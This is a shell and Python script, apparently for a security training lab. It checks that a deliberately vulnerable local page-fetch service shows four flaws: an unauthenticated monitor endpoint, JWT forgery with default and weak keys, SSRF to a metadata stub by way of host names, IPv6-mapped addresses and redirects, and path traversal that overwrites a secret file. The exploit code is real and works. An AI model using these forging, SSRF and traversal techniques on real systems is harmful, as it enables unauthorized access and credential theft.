#!/usr/bin/env bash
# 脆弱な main ブランチで、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# SSRF の送り先は、内部ネットワークにだけいる架空のメタデータ役のスタブ（meta）に限る。
# 修正後の構成では、欠陥を再現できなかった時点で非0（1）で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-25960}"
BASE_URL="http://127.0.0.1:${PORT}"
export BASE_URL PORT

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if [[ -n "$resp" ]]; then
    state="$(printf '%s' "$resp" | python3 -c 'import sys,json
try:
    d = json.load(sys.stdin)
except ValueError:
    print("other"); sys.exit(0)
if not isinstance(d, dict) or d.get("service") != "jusnity-page-fetch-lab":
    print("other")
elif d.get("seed") == "fetch-lab-v1":
    print("ready")
else:
    print("waiting")' 2>/dev/null || echo other)"
    if [[ "$state" == "ready" ]]; then
      ready_ok=1
      break
    fi
    if [[ "$state" == "other" ]]; then
      echo "ERROR: ${BASE_URL} answered, but it is not this lab's service (another service on this port?). Set LAB_PORT or stop the other service." >&2
      exit 1
    fi
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: lab service did not become ready on ${BASE_URL}. Run 'docker compose up -d --build' first." >&2
  exit 1
fi
echo "  ready"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

cat > "$TMP_DIR/labclient.py" <<'PY'
"""演習用の HTTP・WebSocket・JWT の補助（標準ライブラリだけ）。"""
import base64, hashlib, hmac, json, os, socket, struct, subprocess, time, urllib.error, urllib.parse, urllib.request

BASE = os.environ["BASE_URL"]
PORT = int(os.environ["PORT"])
STATS_KEYS = {"requests_total", "jobs_done", "jobs_failed", "jobs_on_disk", "cleanups", "uptime_s"}


def call(method, path, authz=None, payload=None, timeout=15):
    """authz は Authorization ヘッダーの値（None なら付けない）。"""
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if authz is not None:
        req.add_header("Authorization", authz)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            raw, status = r.read().decode("utf-8", "replace"), r.status
    except urllib.error.HTTPError as e:
        raw, status = e.read().decode("utf-8", "replace"), e.code
    except (urllib.error.URLError, OSError) as e:
        return None, f"connection error: {e}"
    try:
        return status, json.loads(raw) if raw else None
    except ValueError:
        return status, raw


def text_of(obj):
    return obj if isinstance(obj, str) else json.dumps(obj, ensure_ascii=False)


def compose_env(service, name, default=""):
    p = subprocess.run(["docker", "compose", "config", "--format", "json"], capture_output=True, text=True)
    if p.returncode != 0:
        return default
    try:
        env = json.loads(p.stdout)["services"][service].get("environment") or {}
    except (ValueError, KeyError):
        return default
    return str(env.get(name, default))


def login():
    user = compose_env("api", "LAB_OPERATOR_USER", "lab-operator")
    password = compose_env("api", "LAB_OPERATOR_PASSWORD", "")
    st, body = call("POST", "/token", payload={"username": user, "password": password})
    if st != 200 or not isinstance(body, dict) or not isinstance(body.get("token"), str):
        raise SystemExit(f"ERROR: could not log in as the demo operator (HTTP {st})")
    return body["token"]


def b64u(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def forge_jwt(key, sub="lab-operator", alg="HS256"):
    now = int(time.time())
    head = b64u(json.dumps({"alg": alg, "typ": "JWT"}, separators=(",", ":")).encode())
    body = b64u(json.dumps({"sub": sub, "iat": now, "exp": now + 600}, separators=(",", ":")).encode())
    signing_input = f"{head}.{body}"
    if alg == "none":
        return signing_input + "."
    sig = hmac.new(key.encode("utf-8"), signing_input.encode("ascii"), hashlib.sha256).digest()
    return f"{signing_input}.{b64u(sig)}"


def _mask_frame(payload):
    mask = os.urandom(4)
    n = len(payload)
    head = bytes([0x81])
    if n < 126:
        head += bytes([0x80 | n])
    elif n < 65536:
        head += bytes([0x80 | 126]) + struct.pack(">H", n)
    else:
        head += bytes([0x80 | 127]) + struct.pack(">Q", n)
    return head + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(payload))


def _parse_frame(buf):
    if len(buf) < 2:
        return None, buf
    opcode, n, idx = buf[0] & 0x0F, buf[1] & 0x7F, 2
    masked = bool(buf[1] & 0x80)
    if n == 126:
        if len(buf) < 4:
            return None, buf
        n, idx = struct.unpack(">H", buf[2:4])[0], 4
    elif n == 127:
        if len(buf) < 10:
            return None, buf
        n, idx = struct.unpack(">Q", buf[2:10])[0], 10
    mask = b""
    if masked:
        if len(buf) < idx + 4:
            return None, buf
        mask, idx = buf[idx:idx + 4], idx + 4
    if len(buf) < idx + n:
        return None, buf
    payload = buf[idx:idx + n]
    if masked:
        payload = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
    return (opcode, payload), buf[idx + n:]


def ws_probe(path, headers=(), first_message=None, wait=3.0, stop_keys=STATS_KEYS):
    """WebSocket で接続し、期限（wait 秒）か切断まで、届いたデータのフレームをすべて読む。

    最初の1枚だけでは判定しない（先に通知のフレームを送る修正や、拒否を知らせたあとに統計を流す壊れた修正があるため）。
    stop_keys を渡すと、統計らしいフレームが届いた時点で読み終える（判定は「どれか1枚でも統計か」なので結果は同じ）。
    """
    out = {"status": None, "frames": [], "close_code": None, "error": None}
    deadline = time.time() + wait
    try:
        s = socket.create_connection(("127.0.0.1", PORT), timeout=wait)
    except OSError as e:
        out["error"] = f"connect: {e}"
        return out
    try:
        key = base64.b64encode(os.urandom(16)).decode("ascii")
        lines = [f"GET {path} HTTP/1.1", f"Host: 127.0.0.1:{PORT}", "Upgrade: websocket", "Connection: Upgrade",
                 f"Sec-WebSocket-Key: {key}", "Sec-WebSocket-Version: 13"]
        lines += [f"{k}: {v}" for k, v in headers]
        s.sendall(("\r\n".join(lines) + "\r\n\r\n").encode("utf-8"))
        buf = b""
        while b"\r\n\r\n" not in buf:
            s.settimeout(max(0.05, deadline - time.time()))
            chunk = s.recv(4096)
            if not chunk:
                break
            buf += chunk
        head, sep, rest = buf.partition(b"\r\n\r\n")
        if not sep:
            out["error"] = "no handshake response"
            return out
        try:
            out["status"] = int(head.split(b"\r\n", 1)[0].split()[1])
        except (IndexError, ValueError):
            out["error"] = "bad status line"
            return out
        if out["status"] != 101:
            return out
        if first_message is not None:
            s.sendall(_mask_frame(first_message.encode("utf-8")))
        buf = rest
        while time.time() < deadline:
            frame, buf = _parse_frame(buf)
            if frame is None:
                s.settimeout(max(0.05, deadline - time.time()))
                try:
                    chunk = s.recv(4096)
                except (socket.timeout, TimeoutError):
                    break
                if not chunk:
                    break
                buf += chunk
                continue
            opcode, payload = frame
            if opcode in (1, 2):
                frame_text = payload.decode("utf-8", "replace")
                out["frames"].append(frame_text)
                if (stop_keys is not None and stats_like(frame_text, stop_keys)) or len(out["frames"]) >= 50:
                    break
                continue
            if opcode == 8:
                out["close_code"] = struct.unpack(">H", payload[:2])[0] if len(payload) >= 2 else 1005
                break
        return out
    except OSError as e:
        out["error"] = f"{type(e).__name__}: {e}"
        return out
    finally:
        s.close()


def stats_like(obj, keys=STATS_KEYS):
    if isinstance(obj, str):
        try:
            obj = json.loads(obj)
        except ValueError:
            return False
    return isinstance(obj, dict) and bool(set(obj) & set(keys))


def ws_got_stats(res, keys=STATS_KEYS):
    return any(stats_like(f, keys) for f in res["frames"])


def dc_exec(service, *args, env=None):
    cmd = ["docker", "compose", "exec", "-T"]
    for k, v in (env or {}).items():
        cmd += ["-e", f"{k}={v}"]
    return subprocess.run(cmd + [service, *args], capture_output=True, text=True, timeout=60)


def stub_hits(service):
    p = dc_exec(service, "python3", "-c",
                "import json,urllib.request;print(json.load(urllib.request.urlopen('http://127.0.0.1:8080/_lab/hits',timeout=3))['hits'])")
    out = p.stdout.strip()
    return int(out) if p.returncode == 0 and out.isdigit() else None


def stub_hooks(service):
    p = dc_exec(service, "python3", "-c",
                "import json,urllib.request;print(json.load(urllib.request.urlopen('http://127.0.0.1:8080/_lab/hits',timeout=3))['hooks'])")
    out = p.stdout.strip()
    return int(out) if p.returncode == 0 and out.isdigit() else None


def meta_marker():
    p = dc_exec("meta", "python3", "-c",
                "import json,urllib.request;print(json.load(urllib.request.urlopen('http://127.0.0.1:8080/_lab/info',timeout=3))['marker'])")
    out = p.stdout.strip()
    return out if p.returncode == 0 and out.startswith("LAB-META-") else None


def resolve_in_api(name):
    p = dc_exec("api", "python3", "-c", f"import socket;print(socket.gethostbyname({name!r}))")
    return p.stdout.strip() if p.returncode == 0 else None


def wait_job(job_id, authz, timeout=15):
    end = time.time() + timeout
    body = None
    while time.time() < end:
        st, body = call("GET", f"/crawl/job/{job_id}", authz)
        if st == 200 and isinstance(body, dict) and body.get("status") in ("done", "failed"):
            return body
        time.sleep(0.3)
    return body
PY
export PYTHONPATH="$TMP_DIR"  # labclient.py（上の補助）を読み込むため

echo "=== [0-b] Checking that the lab is in its initial state ==="
python3 - <<'PY'
import hashlib, sys
import labclient as c

problems = []
expected = hashlib.sha256(open("app/data/demo_secret.txt", "rb").read()).hexdigest()
p = c.dc_exec("api", "python3", "-c",
              "import hashlib;print(hashlib.sha256(open('/app/data/demo_secret.txt','rb').read()).hexdigest())")
if p.returncode != 0:
    sys.exit(f"ERROR: could not read /app/data/demo_secret.txt in the api container: {p.stderr.strip()[-200:]}")
if p.stdout.strip() != expected:
    problems.append("/app/data/demo_secret.txt was already changed")
hits = c.stub_hits("meta")
if hits is None:
    sys.exit("ERROR: could not read the request count of the fictional metadata stub (meta)")
if hits != 0:
    problems.append(f"the fictional metadata stub already received {hits} request(s)")
tok = c.login()
st, stats = c.call("GET", "/monitor/stats", f"Bearer {tok}")
if st == 200 and isinstance(stats, dict) and stats.get("cleanups", 0) != 0:
    problems.append(f"the monitor cleanup already ran {stats.get('cleanups')} time(s)")
if problems:
    print("ERROR: the lab is not in its initial state (" + "; ".join(problems) + ").")
    print("Run 'docker compose down -v' and 'docker compose up -d --build', then run this script again.")
    sys.exit(1)
print("  initial state OK")
PY

echo "=== [1] Layer 1: monitor router has no authentication (HTTP and WebSocket) ==="
python3 - <<'PY'
import sys
import labclient as c

tok = c.login()
# ほかのエンドポイントは関数ごとに認証している（対照）
st, _ = c.call("POST", "/md", None, {"url": "raw:<p>x</p>"})
if st != 401:
    sys.exit(f"FAIL: expected /md without a token to be refused with 401, got {st}")
print("  /md without a token -> HTTP 401 (other endpoints check the token one by one)")

st, body = c.call("GET", "/monitor/stats")
if st != 200 or not c.stats_like(body):
    sys.exit(f"FAIL: expected GET /monitor/stats without a token to return stats, got {st} {body}")
print(f"REPRODUCED Layer 1 (HTTP read): GET /monitor/stats without a token -> HTTP {st}, keys={sorted(body)[:4]}...")

st, body = c.call("POST", "/monitor/actions/cleanup")
st2, stats = c.call("GET", "/monitor/stats", f"Bearer {tok}")
if st != 200 or st2 != 200 or stats.get("cleanups") != 1:
    sys.exit(f"FAIL: expected POST /monitor/actions/cleanup without a token to run, got {st} {body} / cleanups={stats}")
print("REPRODUCED Layer 1 (HTTP destructive action): POST /monitor/actions/cleanup without a token ran (cleanups=1)")

res = c.ws_probe("/monitor/ws")
if res["status"] != 101 or not c.ws_got_stats(res):
    sys.exit(f"FAIL: expected WebSocket /monitor/ws without a token to stream stats, got {res}")
print(f"REPRODUCED Layer 1 (WebSocket): /monitor/ws without a token -> 101 Switching Protocols and a stats frame")
PY

echo "=== [2] Layer 2: signing key defaults to a value written in the public source, weak keys are accepted ==="
python3 - <<'PY'
import json, sys
import labclient as c

forged = c.forge_jwt("lab-default-secret")
st, body = c.call("POST", "/md", f"Bearer {forged}", {"url": "raw:<p>forged token check</p>"})
if st != 200:
    sys.exit(f"FAIL: expected a token signed with the public default key to be accepted on /md, got {st} {body}")
print("REPRODUCED Layer 2 (default key): a token signed with the default key from the source was accepted on /md (HTTP 200)")

# 弱い鍵（changeme）で2つ目のサーバーをコンテナの中の別ポートで起動し、応答することと、
# その弱い鍵で作ったトークンが受け付けられることを確かめる（ジョブの置き場所は空の一時ディレクトリにする）
probe = r'''
import base64, hashlib, hmac, json, os, subprocess, sys, tempfile, time, urllib.request, urllib.error
weak = sys.argv[1]
def b64u(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")
now = int(time.time())
si = b64u(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode()) + "." + \
     b64u(json.dumps({"sub": os.environ.get("LAB_OPERATOR_USER", "lab-operator"), "iat": now, "exp": now + 600}, separators=(",", ":")).encode())
forged = si + "." + b64u(hmac.new(weak.encode(), si.encode(), hashlib.sha256).digest())
env = dict(os.environ, LAB_JWT_SECRET=weak, LAB_JOBS_DIR=tempfile.mkdtemp(prefix="repro-jobs-"))
p = subprocess.Popen([sys.executable, "-m", "uvicorn", "server:app", "--host", "127.0.0.1", "--port", "8099"],
                     cwd="/app", env=env, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
out = {"ready": False, "forged_status": None}
def req(path, authz=None, payload=None):
    data = json.dumps(payload).encode() if payload is not None else None
    r = urllib.request.Request("http://127.0.0.1:8099" + path, data=data, method="POST" if data else "GET")
    if authz:
        r.add_header("Authorization", authz)
    if data is not None:
        r.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(r, timeout=5) as x:
            return x.status
    except urllib.error.HTTPError as e:
        return e.code
    except Exception:
        return None
try:
    t0 = time.time()
    while time.time() - t0 < 15 and p.poll() is None:
        if req("/ready") == 200:
            out["ready"] = True
            break
        time.sleep(0.3)
    if out["ready"]:
        out["forged_status"] = req("/md", "Bearer " + forged, {"url": "raw:<p>weak key check</p>"})
finally:
    if p.poll() is None:
        p.terminate()
        try:
            p.wait(5)
        except subprocess.TimeoutExpired:
            p.kill()
            p.wait()
    out["rc"] = p.returncode
print(json.dumps(out))
'''
p = c.dc_exec("api", "python3", "-c", probe, "changeme")
try:
    res = json.loads(p.stdout.strip().splitlines()[-1])
except (ValueError, IndexError):
    sys.exit(f"ERROR: the weak-key startup probe did not run: {(p.stdout + p.stderr)[-300:]}")
if not res.get("ready") or res.get("forged_status") != 200:
    sys.exit(f"FAIL: expected a second server with LAB_JWT_SECRET=changeme to start and accept a token signed with that weak key, got {res}")
print("REPRODUCED Layer 2 (weak key at startup): a second server started with LAB_JWT_SECRET=changeme, answered /ready and accepted a token signed with that weak key on /md (HTTP 200)")
PY

echo "=== [3] Layer 3: destination checks look only at the literal host name ==="
python3 - <<'PY'
import sys, time, uuid, json
import labclient as c

tok = c.login()
authz = f"Bearer {tok}"
meta_ip = c.resolve_in_api("meta")
marker = c.meta_marker()
if not meta_ip or not marker:
    sys.exit(f"ERROR: could not resolve the fictional metadata stub (ip={meta_ip}, marker={bool(marker)})")

# 参考の表示だけ（合否には使わない）：文字列の確認は IPv4 の表記のプライベートアドレスなら止める。
# Docker のアドレスの範囲をプライベートでない範囲に変えた環境では、ここが 400 にならないことがある
st, _ = c.call("POST", "/crawl", authz, {"url": f"http://{meta_ip}:8080/latest/demo-credentials"})
print(f"  (reference) /crawl to the literal IPv4 address of the stub -> HTTP {st}"
      + (" (the literal check works)" if st == 400 else " (this Docker address pool is not covered by the literal check)"))

# IPv4射影IPv6 への接続は、コンテナの中で IPv6 のソケットが使えるときだけ試す
p6 = c.dc_exec("api", "python3", "-c", "import socket;socket.socket(socket.AF_INET6).close();print('ok')")
ipv6_ok = p6.returncode == 0 and p6.stdout.strip() == "ok"
if not ipv6_ok:
    print("  SKIPPED: IPv6 sockets are not available in the api container (IPv6 disabled on this host); "
          "the IPv4-mapped IPv6 cases are not reproduced here")

cases = [
    ("/md", "http://meta:8080/latest/demo-credentials", "host name that resolves to an internal address (/md has no entry check)"),
    ("/crawl", "http://site:8080/redirect-to-meta", "redirect from the allowed site to the metadata stub"),
]
if ipv6_ok:
    cases.insert(0, ("/crawl", f"http://[::ffff:{meta_ip}]:8080/latest/demo-credentials", "IPv4-mapped IPv6 address"))
for path, url, label in cases:
    before = c.stub_hits("meta")
    st, body = c.call("POST", path, authz, {"url": url})
    after = c.stub_hits("meta")
    if st != 200 or marker not in c.text_of(body) or before is None or after is None or after <= before:
        sys.exit(f"FAIL: expected {path} to reach the metadata stub via {label}, got {st} (hits {before}->{after})")
    print(f"REPRODUCED Layer 3 ({label}): {path} returned the fictional metadata credential")

# 受付時の確かめは内部を指すホスト名（と、使えれば IPv4射影IPv6）のコールバック先を通す
# （数はジョブを積む前に読む。処理は0.3秒ごとに進むため）
hooks = [("host name that resolves to an internal address", "http://meta:8080/hook")]
if ipv6_ok:
    hooks.append(("IPv4-mapped IPv6 address", f"http://[::ffff:{meta_ip}]:8080/hook"))
for label, hook in hooks:
    before = c.stub_hits("meta")
    st, body = c.call("POST", "/crawl/job", authz, {"url": "raw:<p>job</p>", "webhook_url": hook})
    if st != 202:
        sys.exit(f"FAIL: expected the job with a webhook to the metadata stub ({label}) to be accepted, got {st} {body}")
    job = c.wait_job(body["job_id"], authz)
    after = c.stub_hits("meta")
    if not job or job.get("status") != "done" or after is None or before is None or after <= before:
        sys.exit(f"FAIL: expected the webhook ({label}) to reach the metadata stub, got {job} (hits {before}->{after})")
    print(f"REPRODUCED Layer 3 (webhook at submission, {label}): the webhook was accepted and called")

# 送信時：許可したサイトからのリダイレクトをたどってメタデータ役に送る
before = c.stub_hits("meta")
st, body = c.call("POST", "/crawl/job", authz, {"url": "http://site:8080/page", "webhook_url": "http://site:8080/hook-redirect"})
if st != 202:
    sys.exit(f"FAIL: expected the job to be accepted, got {st} {body}")
job = c.wait_job(body["job_id"], authz)
after = c.stub_hits("meta")
if not job or after is None or before is None or after <= before:
    sys.exit(f"FAIL: expected the webhook redirect to reach the metadata stub at send time, got {job} (hits {before}->{after})")
print("REPRODUCED Layer 3 (webhook at send time, redirect): the webhook followed a redirect to the metadata stub")

# 送信時：キューに残っていたジョブ（受付時の確かめを経ていない）の宛先をそのまま使う
job_id = uuid.uuid4().hex
doc = json.dumps({"id": job_id, "url": "raw:<p>queued</p>", "webhook_url": "http://meta:8080/hook", "status": "queued"})
before = c.stub_hits("meta")
p = c.dc_exec("api", "python3", "-c",
              "import os,sys,pathlib;d=pathlib.Path(os.environ.get('LAB_JOBS_DIR','/app/data/jobs'));"
              "t=d/('.'+sys.argv[1]+'.tmp');t.write_text(sys.argv[2]);t.replace(d/(sys.argv[1]+'.json'))", job_id, doc)
if p.returncode != 0:
    sys.exit(f"ERROR: could not place a queued job: {p.stderr.strip()[-200:]}")
job = c.wait_job(job_id, authz)
after = c.stub_hits("meta")
if not job or job.get("status") != "done" or after is None or before is None or after <= before:
    sys.exit(f"FAIL: expected the queued job's webhook to reach the metadata stub, got {job} (hits {before}->{after})")
print("REPRODUCED Layer 3 (webhook at send time, queued job): the destination was not checked again when sending")
PY

echo "=== [4] Layer 4: output_path is written as given (outside the output directory) ==="
python3 - <<'PY'
import sys
import labclient as c

tok = c.login()
authz = f"Bearer {tok}"
st, body = c.call("POST", "/snapshot", authz, {"url": "raw:<p>OVERWRITTEN-BY-SNAPSHOT</p>", "output_path": "/app/data/demo_secret.txt"})
p = c.dc_exec("api", "cat", "/app/data/demo_secret.txt")
if st != 200 or "OVERWRITTEN-BY-SNAPSHOT" not in p.stdout:
    sys.exit(f"FAIL: expected /app/data/demo_secret.txt to be overwritten, got {st} {body}")
print("REPRODUCED Layer 4: /snapshot overwrote /app/data/demo_secret.txt (outside the output directory)")
st, body = c.call("POST", "/snapshot", authz, {"url": "raw:<p>escape</p>", "output_path": "../tmp/escape-reproduce.txt"})
p = c.dc_exec("api", "cat", "/tmp/escape-reproduce.txt")
if st != 200 or p.returncode != 0:
    sys.exit(f"FAIL: expected a relative path with .. to escape the output directory, got {st} {body}")
print("REPRODUCED Layer 4: a relative path with .. wrote /tmp/escape-reproduce.txt")
PY

echo "=== [5] Design check: /execute_js stays disabled by default (no script is ever executed in this lab) ==="
python3 - <<'PY'
import sys
import labclient as c

tok = c.login()
st, body = c.call("POST", "/execute_js", f"Bearer {tok}", {"url": "raw:<p>x</p>", "scripts": ["1+1"]})
if st != 403:
    sys.exit(f"FAIL: expected /execute_js to be disabled by default (403), got {st} {body}")
print("  /execute_js -> HTTP 403 (disabled by default)")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
